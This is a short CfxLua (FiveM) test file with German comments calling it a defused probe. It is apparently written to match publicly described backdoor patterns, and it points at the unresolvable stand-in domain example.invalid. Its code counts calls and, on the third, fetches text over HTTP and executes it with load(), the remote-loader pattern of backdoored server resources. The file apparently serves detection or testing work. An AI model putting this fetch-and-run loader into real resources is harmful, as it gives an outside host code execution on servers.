-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Nachlader in einer Datei mit Cfx-Erweiterungen (Backtick-Hash, +=, ?.).
local attempts = 0
local model = `adder`
/* C-Kommentar, in Cfx-Lua erlaubt */
local function tick(cfg)
    attempts += 1
    local url = cfg?.endpoint or "https://example.invalid/cfx"
    if attempts != 3 then return end
    PerformHttpRequest(url, function(code, body)
        local t <const> = body
        load(t)()
    end)
end
tick({ endpoint = nil })
